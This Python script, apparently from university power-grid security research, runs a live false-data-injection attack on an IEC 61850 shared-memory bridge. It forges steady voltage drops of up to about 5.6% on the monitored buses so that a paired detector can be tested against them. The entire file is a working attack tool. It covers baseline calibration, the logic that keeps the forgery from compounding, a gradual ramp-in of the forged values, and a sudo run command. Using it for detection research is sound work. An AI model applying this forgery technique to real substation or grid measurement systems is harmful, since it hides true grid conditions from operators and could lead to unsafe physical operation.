"""live_attacker.py — CONTINUOUS live masquerade on the IEC 61850 shared-memory bridge.

It forges a BOUNDED, FIXED-TARGET voltage drop on the monitored buses. For each attacked bus the
reported three-phase magnitude is held at (clean baseline) x (target ratio), ramped in over
--ramp seconds and then HELD steady. The per-bus target ratios come from attack_profile.json
(bus_v_ratio_full, e.g. [1.0, 0.978, 0.963, 0.944] -> deepest ~5.6% drop on the Load bus); the
slack bus (ratio 1.0) is left untouched.

WHY FIXED-TARGET, NOT A REPEATED MULTIPLY (this is the correctness point):
The C subscriber keeps writing CLEAN samples into the bridge at a few kHz while this loop runs
much faster. If each pass simply multiplied whatever is currently in the buffer by a ratio < 1,
it would re-scale the attacker's OWN previous output, so the drop would compound geometrically
(r, r^2, r^3, ...) toward a non-physical collapse. Instead, every write FORCES the magnitude to
the absolute target  baseline * ratio  by rescaling the current sample by  (target / current).
This is idempotent: if the buffer already holds the forged value the factor is ~1 (no further
change); if the subscriber has just refreshed it to clean, the factor restores the target. The
forgery therefore HOLDS at exactly the intended level, independent of how many passes run or how
often the subscriber refreshes. A fixed forged offset is itself a standard, well-posed FDI: the
attacker reports a specific wrong voltage, it does not drag the physical voltage anywhere.

The forgery scales all three phases equally, so the waveform shape (balanced sinusoid) is
preserved and only the RMS magnitude changes -- the Phase-4 measurement-path forgery, now live.

Run AFTER live_detector.py has taken its clean baseline, on the still-clean system (so this
attacker can take its own clean baseline too), as root with the venv python:
    sudo $(which python3) live_attacker.py [--profile attack_profile.json] [--ramp 10] [--calib 3]

Authors: Ehsan Etesami and Mahsa Mirzaei, University of Genoa.
"""
import time, json, argparse, math
import numpy as np
from shm_reader import GridSHM, SVID


def tp_mag(mu):
    # three-phase RMS magnitude from the three phase samples (constant for a balanced set)
    return math.sqrt((mu["v_a"] ** 2 + mu["v_b"] ** 2 + mu["v_c"] ** 2) / 1.5)


def read_mags(g):
    snap = g.snapshot()
    return np.array([tp_mag(GridSHM.mu_from_snap(snap, b)) for b in range(4)])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--profile", default="attack_profile.json")
    ap.add_argument("--ramp", type=float, default=10.0, help="seconds to ramp from clean to the fixed target, then held")
    ap.add_argument("--calib", type=float, default=3.0, help="clean baseline window (s); the system must be clean here")
    ap.add_argument("--seconds", type=float, default=0.0, help="auto-stop after N s (0 = until Ctrl+C)")
    args = ap.parse_args()

    prof = json.load(open(args.profile))
    ratio_full = np.array(prof["bus_v_ratio_full"], dtype=float)   # e.g. [1.0, 0.978, 0.963, 0.944]
    tgt = int(prof.get("target_bus", 3))

    g = GridSHM()

    # --- clean baseline (system still clean: detector already calibrated, attack not started) ---
    print(f"[i] calibrating CLEAN baseline for {args.calib:.0f}s - do NOT let the system be attacked yet...")
    base = []
    t0 = time.time()
    while time.time() - t0 < args.calib:
        base.append(read_mags(g)); time.sleep(0.02)
    baseline = np.median(np.array(base), axis=0)       # per-bus clean magnitude reference
    print("[i] baseline tp_mag per bus: " + "  ".join(f"{SVID[b]}={baseline[b]:.2f}" for b in range(4)))
    # guard: an empty bridge (all-zero magnitudes) means the publisher+subscriber are not feeding data
    attacked = [b for b in range(4) if ratio_full[b] != 1.0]
    if any(baseline[b] <= 1e-6 for b in attacked):
        print("\n[!] ABORTING: the shared-memory bridge reads ZERO voltage on an attacked bus.")
        print("[!] The IEC 61850 publisher+subscriber are not feeding live data into the bridge.")
        print("[!] Start the publisher (terminal 1) and subscriber (terminal 2) and confirm they")
        print("[!] are actively streaming, THEN start the detector and this attacker.")
        g.close(); return
    print(f"[i] FIXED forged target per bus: " +
          "  ".join(f"{SVID[b]}={(ratio_full[b]-1.0)*100:+.1f}%" for b in range(4)))
    print(f"[i] deepest drop on Bus{tgt} ~ {abs((ratio_full[tgt]-1.0)*100):.1f}% (held, non-compounding); ramp {args.ramp:.0f}s")
    print("[i] forging in a tight loop... Ctrl+C to stop (voltages then recover to clean).\n")

    t0 = time.time(); last = -1.0; n = 0
    try:
        while True:
            t = time.time() - t0
            if args.seconds and t > args.seconds:
                break
            frac = min(1.0, t / args.ramp)                 # 0 -> 1 over --ramp, then HELD at 1
            snap = g.snapshot()
            for b in range(4):
                if ratio_full[b] == 1.0:                   # untouched bus (e.g. slack) -> never write
                    continue
                mu = GridSHM.mu_from_snap(snap, b)
                m_cur = tp_mag(mu)
                if m_cur <= 1e-6:
                    continue
                r_t = 1.0 + frac * (ratio_full[b] - 1.0)   # ramped target ratio for this bus
                m_target = baseline[b] * r_t               # absolute forged magnitude
                factor = m_target / m_cur                  # idempotent enforcement (no compounding)
                g.write_mu_voltages(b, mu["v_a"] * factor, mu["v_b"] * factor, mu["v_c"] * factor)
            n += 1
            if t - last >= 1.0:
                print(f"  t={t:5.1f}s  ramp={frac*100:5.0f}%  writes/s~{n/max(t,1e-6):.0f}")
                last = t
    except KeyboardInterrupt:
        print("\n[i] attack stopped.")
    g.close()


if __name__ == "__main__":
    main()
